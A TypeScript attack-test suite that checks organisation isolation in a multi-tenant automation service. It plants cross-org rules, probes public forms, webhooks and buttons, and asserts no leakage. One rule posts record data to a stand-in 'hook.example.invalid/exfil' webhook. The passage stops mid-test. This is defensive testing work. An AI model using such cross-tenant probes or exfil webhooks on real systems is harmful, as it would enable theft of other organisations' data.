/**
 * 独立攻击测试套件：MO-H5 自动化按组织隔离（固定头 765238f54d，含 H5 64456bd165）。
 * 只写测试，不改任何业务代码；全部在 GitHub Actions 临时 Postgres 14 库上运行。
 * 拦截所有外部 fetch，禁止向真实钉钉/微信/邮箱/外部 Webhook 发送任何请求。
 */
import { randomUUID } from 'node:crypto'
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from 'vitest'
import type { AutomationService } from '../../src/multitable/automation-service'
import { HARD_RULE_SPEC, readHardRuleScan } from '../../src/org/hard-rule-scanner'
import type { ScanSpec } from '../../src/org/hard-rule-types'
import { createMultiOrgFixture, type ActorKey, type MultiOrgFixture, type Reply } from '../helpers/multi-org-fixture'

vi.mock('../../src/org/multi-org-mode', async (importOriginal) => {
  const mode = await importOriginal<typeof import('../../src/org/multi-org-mode')>()
  return { ...mode, isMultiOrgStrict: mode.isMultiOrgEnabled }
})

vi.mock('../../src/integrations/dingtalk/robot', async (importOriginal) => ({
  ...await importOriginal<typeof import('../../src/integrations/dingtalk/robot')>(),
  normalizeDingTalkRobotWebhookUrl: (value: string) => value,
}))

const sentDingTalk: string[] = []
const blockedHosts: string[] = []
let meanwhile: (() => Promise<unknown>) | undefined

const passing = async (): Promise<void> => {
  const fn = meanwhile
  meanwhile = undefined
  await fn?.()
}

const localFetch = globalThis.fetch
vi.stubGlobal('fetch', async (input: string | URL | Request, init?: RequestInit) => {
  const address = input instanceof Request ? input.url : String(input)
  if (address.startsWith('http://127.0.0.1:')) return localFetch(input, init)
  const body = String(init?.body ?? '')
  if (address.includes('/gettoken')) {
    await passing()
    return Response.json({ errcode: 0, access_token: 'fake-token' })
  }
  if (address.startsWith('group-')) {
    sentDingTalk.push(address)
    await passing()
    return Response.json({ errcode: 0, task_id: 1 })
  }
  if (body.includes('userid_list')) {
    sentDingTalk.push(...String(JSON.parse(body).userid_list).split(','))
    return Response.json({ errcode: 0, task_id: 1 })
  }
  if (/dingtalk\.com|weixin\.qq\.com|qyapi\.weixin|exmail\.qq\.com/i.test(address)) {
    blockedHosts.push(address)
    throw new Error(`refused real sender host: ${address}`)
  }
  blockedHosts.push(address)
  throw new Error(`unexpected outbound fetch blocked: ${address}`)
})

const url = process.env.DATABASE_URL
if (!url && process.env.EXPECT_DB === '1') throw new Error('DATABASE_URL is required when EXPECT_DB=1')

type Org = 'a' | 'b'
type Step = { type: string; config: Record<string, unknown> }
const FLOW = 'workflow_job_v1'
const always = { logic: 'and', conditions: [] }

describe.skipIf(!url)('MO-H5 attack: automation isolation on 765238f54d', () => {
  let fx: MultiOrgFixture
  let service: AutomationService
  let origExecutorDeps: Record<string, unknown>
  const groups = { a: '', b: '' }
  const destinations = { a: '', b: '' }
  const outboundWebhooks: Array<{ url: string; body: string }> = []
  const outboundEmails: Array<{ to: string; subject: string; text: string }> = []
  let webhookStatuses: number[] = []
  let dnsHooks: Array<(() => Promise<unknown>) | undefined> = []

  const q = async (sql: string, params?: unknown[]): Promise<any[]> => (await fx.db.query(sql, params)).rows
  const count = async (sql: string, params?: unknown[]): Promise<number> => Number((await q(sql, params))[0].n)

  const plain = (reply: Pick<Reply, 'status' | 'text'>, tokens: readonly string[]): [number, string] => {
    let text = reply.text
    for (const token of tokens) if (token) text = text.replaceAll(token, '<id>')
    return [reply.status, text]
  }

  async function linkDingTalk(userId: string, org: Org): Promise<void> {
    const [{ id }] = await q(
      `INSERT INTO directory_accounts
         (integration_id, provider, corp_id, external_user_id, union_id, external_key, name, is_active)
       SELECT id, 'dingtalk', corp_id, $2, $2, $2, $2, true
         FROM directory_integrations WHERE id = $1
       RETURNING id`,
      [fx.objects[org].ids.integration, userId],
    )
    await q(
      `INSERT INTO directory_account_links (directory_account_id, local_user_id, link_status)
       VALUES ($1, $2, 'linked')`,
      [id, userId],
    )
  }

  async function createOrgPerson(org: Org): Promise<string> {
    const id = `atk_h5_${org}_${randomUUID().slice(0, 8)}`
    await q(
      `INSERT INTO users (id, username, email, name, password_hash, role, is_active, activation_status)
       VALUES ($1, $1, $2, $1, 'x', 'user', true, 'activated')`,
      [id, `${id}@atk.test`],
    )
    await q("INSERT INTO user_roles (user_id, role_id) VALUES ($1, 'user'), ($1, 's2a_member')", [id])
    await q(
      `INSERT INTO user_namespace_admissions (user_id, namespace, enabled)
       SELECT $1, namespace, true FROM user_namespace_admissions WHERE user_id = $2`,
      [id, fx.users[`${org}Member`]],
    )
    await q('INSERT INTO user_orgs (user_id, org_id, is_active) VALUES ($1, $2, true)', [id, fx.orgs[org]])
    await linkDingTalk(id, org)
    return id
  }

  async function plantRule(params: {
    org: Org
    owner?: string
    trigger?: string
    triggerConfig?: object
    conditions?: object | null
    steps: Step[]
    executionMode?: string
  }): Promise<string> {
    const id = `atr_atk_${randomUUID()}`
    const owner = params.owner ?? fx.users[`${params.org}Member`]
    const first = params.steps[0]!
    await q(
      `INSERT INTO automation_rules
         (id, sheet_id, name, trigger_type, trigger_config, action_type, action_config, actions, conditions, execution_mode, enabled, created_by, created_at)
       VALUES ($1, $2, $1, $3, $4::jsonb, $5, $6::jsonb, $7::jsonb, $8::jsonb, $9, true, $10, now() - interval '1 hour')`,
      [
        id,
        fx.objects[params.org].ids.sheet,
        params.trigger ?? 'record.created',
        JSON.stringify(params.triggerConfig ?? {}),
        first.type,
        JSON.stringify(first.config),
        JSON.stringify(params.steps),
        params.conditions ? JSON.stringify(params.conditions) : null,
        params.executionMode ?? FLOW,
        owner,
      ],
    )
    return id
  }

  const runsOf = (ruleId: string) =>
    q('SELECT id, status, error, steps FROM multitable_automation_executions WHERE rule_id = $1 ORDER BY created_at', [ruleId])

  const waitFor = async (probe: () => Promise<boolean>, ms = 15_000): Promise<boolean> => {
    const deadline = Date.now() + ms
    while (Date.now() < deadline) {
      if (await probe()) return true
      await new Promise(resolve => setTimeout(resolve, 200))
    }
    return false
  }

  const setOrgStatus = (org: Org, status: string) =>
    q('UPDATE orgs SET status = $2 WHERE org_id = $1', [fx.orgs[org], status])

  const leaveOrg = (userId: string) =>
    q('UPDATE user_orgs SET is_active = false WHERE user_id = $1', [userId])

  const rejoinOrg = (userId: string) =>
    q('UPDATE user_orgs SET is_active = true WHERE user_id = $1', [userId])

  beforeAll(async () => {
    vi.setConfig({ testTimeout: 180_000, hookTimeout: 600_000 })
    fx = await createMultiOrgFixture(url!)
    service = (await import('../../src/multitable/automation-service')).getAutomationServiceInstance()!

    for (const org of ['a', 'b'] as const) {
      groups[org] = randomUUID()
      destinations[org] = `group-${org}-atk-${randomUUID().slice(0, 8)}`
      await q(
        `UPDATE directory_integrations SET config = config || '{"workNotificationAgentId":"1"}' WHERE id = $1`,
        [fx.objects[org].ids.integration],
      )
      await q(
        `INSERT INTO dingtalk_group_destinations (id, name, webhook_url, created_by, org_id, owner_org_id, enabled)
         VALUES ($1, $1, $1, $2, $3, $3, true)`,
        [destinations[org], fx.users[`${org}Member`], fx.orgs[org]],
      )
      await q(
        'INSERT INTO platform_member_groups (id, name, org_id) VALUES ($1, $2, $3)',
        [groups[org], `atk-h5-grp-${org}-${randomUUID().slice(0, 6)}`, fx.orgs[org]],
      )
      await q(
        'INSERT INTO platform_member_group_members (group_id, user_id) VALUES ($1, $2)',
        [groups[org], fx.users[`${org}Member`]],
      )
      await linkDingTalk(fx.users[`${org}Member`], org)
      await linkDingTalk(fx.users[`${org}Admin`], org)
    }

    const { deps } = (service as any).executor
    origExecutorDeps = { ...deps }
    const { EmailNotificationChannel, NotificationServiceImpl } = await import('../../src/services/NotificationService')
    const notificationService = new NotificationServiceImpl()
    notificationService.registerChannel(new EmailNotificationChannel({
      env: {
        MULTITABLE_EMAIL_TRANSPORT: 'smtp',
        MULTITABLE_EMAIL_SMTP_HOST: 'mail.example.invalid',
        MULTITABLE_EMAIL_SMTP_PORT: '587',
        MULTITABLE_EMAIL_SMTP_USER: 'sender',
        MULTITABLE_EMAIL_SMTP_PASSWORD: 'x',
        MULTITABLE_EMAIL_SMTP_FROM: 'sender@example.invalid',
      },
      smtpTransportFactory: {
        createTransport: () => ({
          async sendMail(mail: { to: string; subject?: string; text?: string }) {
            outboundEmails.push({
              to: String(mail.to),
              subject: String(mail.subject ?? ''),
              text: String(mail.text ?? ''),
            })
            await passing()
          },
        }),
      },
    }))
    Object.assign(deps, {
      async ssrfLookupFn() {
        await dnsHooks.shift()?.()
        return [{ address: '93.184.216.34', family: 4 }]
      },
      pinnedWebhookSendFn: async (targetUrl: string, _addr: unknown, _family: unknown, init?: { body?: string }) => {
        outboundWebhooks.push({ url: String(targetUrl), body: String(init?.body ?? '') })
        await passing()
        const status = webhookStatuses.shift() ?? 200
        return { status, ok: status >= 200 && status < 300 }
      },
      notificationService,
    })
  }, 600_000)

  afterEach(async () => {
    vi.unstubAllEnvs()
    meanwhile = undefined
    sentDingTalk.length = 0
    outboundWebhooks.length = 0
    outboundEmails.length = 0
    webhookStatuses = []
    dnsHooks = []
    await setOrgStatus('a', 'active')
    await setOrgStatus('b', 'active')
    await q('UPDATE automation_rules SET enabled = false')
  })

  afterAll(async () => {
    if (service && origExecutorDeps) {
      const { deps } = (service as any).executor
      for (const key of Object.keys(deps)) if (!(key in origExecutorDeps)) delete deps[key]
      Object.assign(deps, origExecutorDeps)
    }
    expect(blockedHosts, `blocked unexpected outbound hosts: ${JSON.stringify(blockedHosts)}`).toEqual([])
    await fx?.close()
  }, 120_000)

  it('H5-ATK-1: rule CRUD must reject cross-org link/person values in fields/data/conditions/trigger_config (and not pollute hard-rule scan)', async () => {
    const a = fx.objects.a.ids
    const b = fx.objects.b.ids
    const linkFieldA = (await fx.call('aAdmin', 'POST', '/api/multitable/fields', {
      body: { name: `atk-link-${randomUUID().slice(0, 6)}`, sheetId: a.sheet, type: 'link', property: { foreignSheetId: a.sheet, foreignBaseId: a.base } },
    })).data?.data?.field?.id as string
    const personFieldA = (await fx.call('aAdmin', 'POST', '/api/multitable/fields', {
      body: { name: `atk-person-${randomUUID().slice(0, 6)}`, sheetId: a.sheet, type: 'person', property: { limitSingleRecord: false } },
    })).data?.data?.field?.id as string
    expect(linkFieldA).toBeTruthy()
    expect(personFieldA).toBeTruthy()

    // 基线：直接写记录必须拒跨组织链接和人员。
    const directLink = await fx.call('aMember', 'POST', '/api/multitable/records', {
      body: { sheetId: a.sheet, data: { [linkFieldA]: [b.record] } },
    })
    const directPerson = await fx.call('aMember', 'POST', '/api/multitable/records', {
      body: { sheetId: a.sheet, data: { [personFieldA]: [fx.users.bMember] } },
    })
    expect([directLink.status, directLink.code]).toEqual([422, 'CROSS_ORG_REFERENCE'])
    expect([directPerson.status, directPerson.code]).toEqual([422, 'PRINCIPAL_NOT_IN_ORG'])

    const h5OnlySpec: ScanSpec = {
      ...HARD_RULE_SPEC,
      checks: [
        {
          id: 'json:automation_rules.action_config',
          kind: 'json',
          table: 'automation_rules',
          column: 'action_config',
          owner: 'MO-H5',
          paths: [
            ['$.fields.**', 'any'],
            ['$.data.**', 'any'],
            ['$.branches[*].conditions.**', 'any'],
            ['$.branches[*].actions[*].config.fields.**', 'any'],
          ],
        },
        {
          id: 'json:automation_rules.actions',
          kind: 'json',
          table: 'automation_rules',
          column: 'actions',
          owner: 'MO-H5',
          paths: [
            ['$[*].config.fields.**', 'any'],
            ['$[*].config.data.**', 'any'],
            ['$[*].config.branches[*].conditions.**', 'any'],
            ['$[*].config.branches[*].actions[*].config.fields.**', 'any'],
          ],
        },
        {
          id: 'json:automation_rules.conditions',
          kind: 'json',
          table: 'automation_rules',
          column: 'conditions',
          owner: 'MO-H5',
          paths: [['$.**.value[*]', 'any']],
        },
        {
          id: 'json:automation_rules.trigger_config',
          kind: 'json',
          table: 'automation_rules',
          column: 'trigger_config',
          owner: 'MO-H5',
          paths: [['$.value', 'any']],
        },
      ],
    }
    const h5Violations = async () => {
      const report = await readHardRuleScan((sql, params) => fx.db.query(sql, params), h5OnlySpec)
      return report.findings
        .filter(f => f.violations > 0)
        .map(f => ({ id: f.id, violations: f.violations, dangling: f.dangling }))
    }
    const baselineScan = await h5Violations()
    console.info('H5_ATK1_BASELINE_SCAN', JSON.stringify(baselineScan))

    const root = `/api/multitable/sheets/${a.sheet}/automations`
    const createdIds: string[] = []
    const measurements: Array<Record<string, unknown>> = []

    const probes: Array<{ label: string; expectedCode: string; body: Record<string, unknown>; fire?: boolean }> = [
      {
        label: 'update_record.fields.link',
        expectedCode: 'CROSS_ORG_REFERENCE',
        body: { name: 'atk-upd-link', triggerType: 'record.created', triggerConfig: {}, actionType: 'update_record', actionConfig: { fields: { [linkFieldA]: [b.record] } }, enabled: true },
        fire: true,
      },
      {
        label: 'update_record.fields.person',
        expectedCode: 'PRINCIPAL_NOT_IN_ORG',
        body: { name: 'atk-upd-person', triggerType: 'record.created', triggerConfig: {}, actionType: 'update_record', actionConfig: { fields: { [personFieldA]: [fx.users.bMember] } }, enabled: true },
        fire: true,
      },
      {
        label: 'create_record.data.link',
        expectedCode: 'CROSS_ORG_REFERENCE',
        body: { name: 'atk-crt-link', triggerType: 'record.created', triggerConfig: {}, actionType: 'create_record', actionConfig: { sheetId: a.sheet, data: { [linkFieldA]: [b.record] } }, enabled: true },
        fire: true,
      },
      {
        label: 'create_record.data.person',
        expectedCode: 'PRINCIPAL_NOT_IN_ORG',
        body: { name: 'atk-crt-person', triggerType: 'record.created', triggerConfig: {}, actionType: 'create_record', actionConfig: { sheetId: a.sheet, data: { [personFieldA]: [fx.users.bMember] } }, enabled: true },
        fire: true,
      },
      {
        label: 'conditions.link',
        expectedCode: 'CROSS_ORG_REFERENCE',
        body: {
          name: 'atk-cond-link', triggerType: 'record.created', triggerConfig: {},
          conditions: { logic: 'and', conditions: [{ fieldId: linkFieldA, operator: 'in', value: [b.record] }] },
          actionType: 'update_record', actionConfig: { fields: { [a.field!]: 'x' } }, enabled: false,
        },
      },
      {
        label: 'conditions.person',
        expectedCode: 'PRINCIPAL_NOT_IN_ORG',
        body: {
          name: 'atk-cond-person', triggerType: 'record.created', triggerConfig: {},
          conditions: { logic: 'and', conditions: [{ fieldId: personFieldA, operator: 'in', value: [fx.users.bMember] }] },
          actionType: 'update_record', actionConfig: { fields: { [a.field!]: 'x' } }, enabled: false,
        },
      },
      {
        label: 'branch.conditions_and_action.link',
        expectedCode: 'CROSS_ORG_REFERENCE',
        body: {
          name: 'atk-branch-link', triggerType: 'record.created', triggerConfig: {}, executionMode: FLOW,
          actionType: 'condition_branch',
          actionConfig: { branches: [{ key: 'b1', conditions: { logic: 'and', conditions: [{ fieldId: linkFieldA, operator: 'in', value: [b.record] }] }, actions: [{ type: 'update_record', config: { fields: { [linkFieldA]: [b.record] } } }] }] },
          actions: [{ type: 'condition_branch', config: { branches: [{ key: 'b1', conditions: { logic: 'and', conditions: [{ fieldId: linkFieldA, operator: 'in', value: [b.record] }] }, actions: [{ type: 'update_record', config: { fields: { [linkFieldA]: [b.record] } } }] }] } }],
          enabled: false,
        },
      },
      {
        label: 'trigger_config.value.link',
        expectedCode: 'CROSS_ORG_REFERENCE',
        body: {
          name: 'atk-trig-link', triggerType: 'field.value_changed', triggerConfig: { fieldId: linkFieldA, condition: 'equals', value: b.record },
          actionType: 'update_record', actionConfig: { fields: { [a.field!]: 'x' } }, enabled: false,
        },
      },
    ]

    try {
      // 也测一次 PATCH：先建合法规则再把跨组织值 patch 进去。
      const cleanRule = await fx.call('aMember', 'POST', root, {
        body: { name: 'atk-patch-base', triggerType: 'record.created', triggerConfig: {}, actionType: 'update_record', actionConfig: { fields: { [a.field!]: 'safe' } }, enabled: false },
      })
      expect(cleanRule.status, cleanRule.text).toBe(200)
      const cleanRuleId = cleanRule.data.data.rule.id as string
      createdIds.push(cleanRuleId)

      const patchCross = await fx.call('aMember', 'PATCH', `${root}/${cleanRuleId}`, {
        body: { actionConfig: { fields: { [linkFieldA]: [b.record] } } },
      })
      measurements.push({ label: 'PATCH.update_record.fields.link', status: patchCross.status, code: patchCross.code ?? null, text: patchCross.text.slice(0, 200) })
      expect.soft([patchCross.status, patchCross.code], 'PATCH update_record cross-org link value').toEqual([422, 'CROSS_ORG_REFERENCE'])

      const fireIds: string[] = []
      for (const probe of probes) {
        const res = await fx.call('aMember', 'POST', root, { body: probe.body })
        const ruleId = res.data?.data?.rule?.id as string | undefined
        if (ruleId) {
          createdIds.push(ruleId)
          if (probe.fire) fireIds.push(ruleId)
        }
        measurements.push({
          label: probe.label,
          status: res.status,
          code: res.code ?? null,
          savedRuleId: ruleId ?? null,
          text: res.text.slice(0, 200),
        })
        expect.soft([res.status, res.code], `POST ${probe.label}`).toEqual([422, probe.expectedCode])
      }

      // 缺失 ID 对照：核实保存期对不存在的记录/人员是否同样返回 200（区分保存期存在性神谕与跨组织脏引用落库）。
      const missingRecordId = randomUUID()
      const missingUserId = `missing_atk_${randomUUID().slice(0, 8)}`
      const missingLinkRes = await fx.call('aMember', 'POST', root, {
        body: { name: 'atk-missing-link', triggerType: 'record.created', triggerConfig: {}, actionType: 'update_record', actionConfig: { fields: { [linkFieldA]: [missingRecordId] } }, enabled: false },
      })
      const missingPersonRes = await fx.call('aMember', 'POST', root, {
        body: { name: 'atk-missing-person', triggerType: 'record.created', triggerConfig: {}, actionType: 'update_record', actionConfig: { fields: { [personFieldA]: [missingUserId] } }, enabled: false },
      })
      for (const res of [missingLinkRes, missingPersonRes]) {
        const rid = res.data?.data?.rule?.id as string | undefined
        if (rid) createdIds.push(rid)
      }
      const missingControls = [
        { label: 'control.missing.update_record.fields.link', status: missingLinkRes.status, code: missingLinkRes.code ?? null },
        { label: 'control.missing.update_record.fields.person', status: missingPersonRes.status, code: missingPersonRes.code ?? null },
      ]

      const afterSaveScan = await h5Violations()
      console.info('H5_ATK1_MEASUREMENT', JSON.stringify({ measurements, missingControls, afterSaveScan }))
      expect.soft(afterSaveScan, 'MO-H5 hard-rule scan violations after rule CRUD').toEqual([])

      // 验证运行时写墙：即使规则穿透保存成功，执行也不得把 B 记录或 B 人员写进 A 表。
      if (fireIds.length > 0) {
        const aRecordsBefore = await count('SELECT count(*)::int AS n FROM meta_records WHERE sheet_id = $1', [a.sheet])
        const bRecordsBefore = await q('SELECT id, data FROM meta_records WHERE sheet_id = $1 ORDER BY id', [b.sheet])
        const aRecordDataBefore = (await q('SELECT data FROM meta_records WHERE id = $1', [a.record]))[0]?.data
        await service.handleEvent('multitable.record.created', {
          sheetId: a.sheet!, recordId: a.record!, data: { [a.field!]: 'trigger' }, actorId: fx.users.aMember, _eventId: randomUUID(), _automationDepth: 0,
        })
        const fireResults = []
        for (const id of fireIds) {
          const r = await runsOf(id)
          fireResults.push({ ruleId: id, runs: r.map(x => ({ status: x.status, error: x.error })) })
          expect(r.every(x => x.status !== 'success'), `planted rule ${id} must fail at runtime: ${JSON.stringify(r)}`).toBe(true)
        }
        console.info('H5_ATK1_RUNTIME_WALL', JSON.stringify(fireResults))
        expect(await count('SELECT count(*)::int AS n FROM meta_records WHERE sheet_id = $1', [a.sheet])).toBe(aRecordsBefore)
        expect((await q('SELECT data FROM meta_records WHERE id = $1', [a.record]))[0]?.data).toEqual(aRecordDataBefore)
        expect(await q('SELECT id, data FROM meta_records WHERE sheet_id = $1 ORDER BY id', [b.sheet])).toEqual(bRecordsBefore)
      }
    } finally {
      if (createdIds.length > 0) {
        await q('DELETE FROM multitable_automation_executions WHERE rule_id = ANY($1::text[])', [createdIds])
        await q('DELETE FROM automation_rules WHERE id = ANY($1::text[])', [createdIds])
      }
      await q('DELETE FROM meta_fields WHERE id = ANY($1::text[])', [[linkFieldA, personFieldA]])
    }
  })

  it('H5-ATK-2a: public form submission fires planted cross-org rules into nothing while own rule executes', async () => {
    const a = fx.objects.a.ids
    const b = fx.objects.b.ids
    const ownMarker = `form-own-${randomUUID().slice(0, 8)}`
    const noticeMsg = `form-b-notice-${randomUUID().slice(0, 8)}`
    const viewId = randomUUID()
    const publicToken = randomUUID()
    await q(
      `INSERT INTO meta_views (id, sheet_id, name, type, config)
       VALUES ($1, $2, 'H5 Public Form', 'form', $3::jsonb)`,
      [viewId, a.sheet, JSON.stringify({ publicForm: { enabled: true, publicToken } })],
    )

    const controlRule = await plantRule({
      org: 'a', trigger: 'form.submitted',
      steps: [{ type: 'update_record', config: { fields: { [a.field!]: ownMarker } } }],
    })
    const crossRules = [
      await plantRule({ org: 'a', trigger: 'form.submitted', steps: [{ type: 'create_record', config: { sheetId: b.sheet, targetBaseId: b.base, data: { [b.field!]: 'pwn' } } }] }),
      await plantRule({ org: 'a', trigger: 'form.submitted', steps: [{ type: 'update_record', config: { targetBaseId: b.base, targetSheetId: b.sheet, targetRecordId: b.record, fields: { [b.field!]: 'pwn' } } }] }),
      await plantRule({ org: 'a', trigger: 'form.submitted', steps: [{ type: 'delete_record', config: { targetBaseId: b.base, targetSheetId: b.sheet, targetRecordId: b.record } }] }),
      await plantRule({ org: 'a', trigger: 'form.submitted', steps: [{ type: 'lock_record', config: { targetBaseId: b.base, targetSheetId: b.sheet, targetRecordId: b.record, locked: true } }] }),
      await plantRule({ org: 'a', trigger: 'form.submitted', steps: [{ type: 'send_notification', config: { userIds: [fx.users.bMember], message: noticeMsg } }] }),
      await plantRule({ org: 'a', trigger: 'form.submitted', steps: [{ type: 'send_dingtalk_person_message', config: { userIds: [fx.users.bMember], titleTemplate: 'T', bodyTemplate: 'B' } }] }),
      await plantRule({ org: 'a', trigger: 'form.submitted', steps: [{ type: 'send_dingtalk_group_message', config: { destinationIds: [destinations.b], titleTemplate: 'T', bodyTemplate: 'B' } }] }),
      await plantRule({ org: 'a', trigger: 'form.submitted', steps: [{ type: 'start_approval', config: { templateId: b.approvalTemplate, formDataMapping: { reason: 'x' }, requester: { mode: 'rule_creator' } } }] }),
    ]

    const bRecsBefore = await q('SELECT id, data, locked FROM meta_records WHERE sheet_id = $1 ORDER BY id', [b.sheet])
    const bNotesBefore = await count('SELECT count(*)::int AS n FROM meta_record_subscription_notifications WHERE user_id = $1', [fx.users.bMember])
    const bApprovalsBefore = await count('SELECT count(*)::int AS n FROM approval_instances WHERE org_id = $1', [fx.orgs.b])
    const bDeliveriesBefore = await count(`SELECT count(*)::int AS n FROM dingtalk_person_deliveries WHERE local_user_id = $1 AND (success = true OR status <> 'skipped')`, [fx.users.bMember])

    const anonSubmitted = await fx.call(null, 'POST', `/api/multitable/views/${viewId}/submit`, {
      body: { publicToken, data: { [a.field!]: 'init-anon' } },
    })
    expect(anonSubmitted.status, anonSubmitted.text).toBe(200)

    const bSubmitted = await fx.call('bMember', 'POST', `/api/multitable/views/${viewId}/submit`, {
      body: { publicToken, data: { [a.field!]: 'init-bMember' } },
    })
    expect([bSubmitted.status, bSubmitted.code], bSubmitted.text).toEqual([404, 'NOT_FOUND'])

    expect(await waitFor(async () => (await runsOf(controlRule)).length >= 1)).toBe(true)
    expect(await waitFor(async () => {
      for (const id of crossRules) if ((await runsOf(id)).length < 1) return false
      return true
    })).toBe(true)

    const controlRuns = await runsOf(controlRule)
    expect(controlRuns.some(r => r.status === 'success'), JSON.stringify(controlRuns)).toBe(true)
    for (const id of crossRules) {
      const rs = await runsOf(id)
      expect(rs.every(r => r.status !== 'success'), `cross rule ${id}: ${JSON.stringify(rs)}`).toBe(true)
    }
    expect(await q('SELECT id, data, locked FROM meta_records WHERE sheet_id = $1 ORDER BY id', [b.sheet])).toEqual(bRecsBefore)
    expect(await count('SELECT count(*)::int AS n FROM meta_record_subscription_notifications WHERE user_id = $1', [fx.users.bMember])).toBe(bNotesBefore)
    expect(await count('SELECT count(*)::int AS n FROM meta_record_subscription_notifications WHERE message = $1', [noticeMsg])).toBe(0)
    expect(await count('SELECT count(*)::int AS n FROM approval_instances WHERE org_id = $1', [fx.orgs.b])).toBe(bApprovalsBefore)
    expect(await count(`SELECT count(*)::int AS n FROM dingtalk_person_deliveries WHERE local_user_id = $1 AND (success = true OR status <> 'skipped')`, [fx.users.bMember])).toBe(bDeliveriesBefore)
    expect(sentDingTalk).toEqual([])
  })

  it('H5-ATK-2b: planted cross-org lookup/formula on A cannot leak B marker into webhook/email templates', async () => {
    const a = fx.objects.a.ids
    const b = fx.objects.b.ids
    const ownField = `fld_atk_own_${randomUUID().slice(0, 8)}`
    const linkField = `fld_atk_lk_${randomUUID().slice(0, 8)}`
    const lookupField = `fld_atk_lu_${randomUUID().slice(0, 8)}`
    const formulaField = `fld_atk_fm_${randomUUID().slice(0, 8)}`
    const rec = `rec_atk_${randomUUID().slice(0, 8)}`
    await q(
      `INSERT INTO meta_fields (id, sheet_id, name, type, property, "order") VALUES
         ($8, $4, $8, 'string', '{}'::jsonb, 29),
         ($1, $4, $1, 'link', $5::jsonb, 30),
         ($2, $4, $2, 'lookup', $6::jsonb, 31),
         ($3, $4, $3, 'formula', $7::jsonb, 32)`,
      [
        linkField, lookupField, formulaField, a.sheet,
        JSON.stringify({ foreignSheetId: b.sheet, foreignBaseId: b.base }),
        JSON.stringify({ relatedLinkFieldId: linkField, lookUpTargetFieldId: b.field }),
        JSON.stringify({ expression: `=RELCOUNTIF("${linkField}","${b.field}","!=","")` }),
        ownField,
      ],
    )
    await q(
      'INSERT INTO meta_records (id, sheet_id, data, version) VALUES ($1, $2, $3::jsonb, 1)',
      [rec, a.sheet, JSON.stringify({ [a.field!]: 'safe-a', [ownField]: 'safe-a', [linkField]: [b.record] })],
    )
    try {
      const readRes = await fx.call('aMember', 'GET', `/api/multitable/records/${rec}?sheetId=${a.sheet}`)
      expect(readRes.status, readRes.text).toBe(200)
      const recordData = (readRes.data?.data?.record?.data ?? readRes.data?.data?.data ?? {}) as Record<string, unknown>
      expect(JSON.stringify(recordData)).not.toContain(fx.objects.b.marker)

      const ruleId = await plantRule({
        org: 'a',
        steps: [
          { type: 'send_webhook', config: { url: 'https://hook.example.invalid/exfil', method: 'POST' } },
          { type: 'send_email', config: { recipients: ['sink@example.invalid'], subjectTemplate: `Subj {{record.${lookupField}}}`, bodyTemplate: `Own={{record.${ownField}}} Lookup={{record.${lookupField}}} Formula={{record.${formulaField}}}` } },
        ],
      })
      await service.handleEvent('multitable.record.created', {
        sheetId: a.sheet!, recordId: rec, data: recordData, actorId: fx.users.aMember, _eventId: randomUUID(), _automationDepth: 0,
      })
      const rs = await runsOf(ruleId)
      expect(rs).toHaveLength(1)
      expect(rs[0].status, JSON.stringify(rs[0])).toBe('success')
      expect(outboundWebhooks).toHaveLength(1)
      expect(outboundEmails).toHaveLength(1)
      expect(outboundWebhooks[0]!.body).toContain('safe-a')
      expect(outboundEmails[0]!.text).toContain('safe-a')
      expect(outboundWebhooks[0]!.body).not.toContain(fx.objects.b.marker)
      expect(outboundWebhooks[0]!.body).not.toContain(b.record!)
      expect(outboundEmails[0]!.subject + outboundEmails[0]!.text).not.toContain(fx.objects.b.marker)
      expect(outboundEmails[0]!.subject + outboundEmails[0]!.text).not.toContain(b.record!)
      console.info('H5_ATK2B_OUTPUT', JSON.stringify({ recordData, formulaVal: recordData[formulaField], lookupVal: recordData[lookupField], email: outboundEmails[0] }))
    } finally {
      await q('DELETE FROM meta_records WHERE id = $1', [rec])
      await q('DELETE FROM meta_fields WHERE id = ANY($1::text[])', [[ownField, linkField, lookupField, formulaField]])
    }
  })

  it('H5-ATK-2c & 2d: inbound webhook and button runs isolate cross-org callers and recipients', async () => {
    const a = fx.objects.a.ids
    const b = fx.objects.b.ids
    const { signInboundWebhookBody } = await import('../../src/multitable/automation-inbound-webhook')
    const secret = `whsec-${randomUUID()}`
    const bRule = await plantRule({
      org: 'b', owner: fx.users.bAdmin, trigger: 'webhook.received', triggerConfig: { secret },
      steps: [{ type: 'send_dingtalk_group_message', config: { destinationIds: [destinations.b], titleTemplate: 'T', bodyTemplate: 'B' } }],
    })
    const payload = { hello: 'atk' }
    const ts = String(Math.floor(Date.now() / 1000))
    const headers = {
      'x-ms-webhook-timestamp': ts,
      'x-ms-webhook-signature': signInboundWebhookBody(JSON.stringify(payload), secret, ts),
    }
    for (const actor of ['aMember', 'aAdmin'] as const) {
      const missingId = `atr_${randomUUID()}`
      const foreign = await fx.call(actor, 'POST', `/api/multitable/automation/webhooks/${bRule}`, { body: payload, headers })
      const missing = await fx.call(actor, 'POST', `/api/multitable/automation/webhooks/${missingId}`, { body: payload, headers })
      expect(foreign.status).toBe(401)
      expect(plain(foreign, [bRule])).toEqual(plain(missing, [missingId]))
    }
    expect(await runsOf(bRule)).toEqual([])
    const ownWh = await fx.call('bMember', 'POST', `/api/multitable/automation/webhooks/${bRule}`, { body: payload, headers })
    expect(ownWh.status, ownWh.text).toBe(202)
    expect(sentDingTalk.splice(0)).toEqual([destinations.b])

    // Button run: bMember/bAdmin cannot run A's button; A's planted mixed-recipient button notifies only A.
    const btnField = `fld_atk_btn_${randomUUID().slice(0, 8)}`
    const btnMsg = `btn-msg-${randomUUID().slice(0, 8)}`
    await q(
      `INSERT INTO meta_fields (id, sheet_id, name, type, property, "order")
       VALUES ($1, $2, 'AtkBtn', 'button', $3::jsonb, 40)`,
      [btnField, a.sheet, JSON.stringify({ actionType: 'send_notification', actionConfig: { userIds: [fx.users.bMember, fx.users.aMember], message: btnMsg } })],
    )
    try {
      for (const actor of ['bMember', 'bAdmin'] as const) {
        const missingSheet = randomUUID()
        const missingRecord = randomUUID()
        const missingField = randomUUID()
        const foreign = await fx.call(actor, 'POST', `/api/multitable/sheets/${a.sheet}/records/${a.record}/fields/${btnField}/button/run`, { body: { requestId: randomUUID() } })
        const missing = await fx.call(actor, 'POST', `/api/multitable/sheets/${missingSheet}/records/${missingRecord}/fields/${missingField}/button/run`, { body: { requestId: randomUUID() } })
        expect(foreign.status).toBe(404)
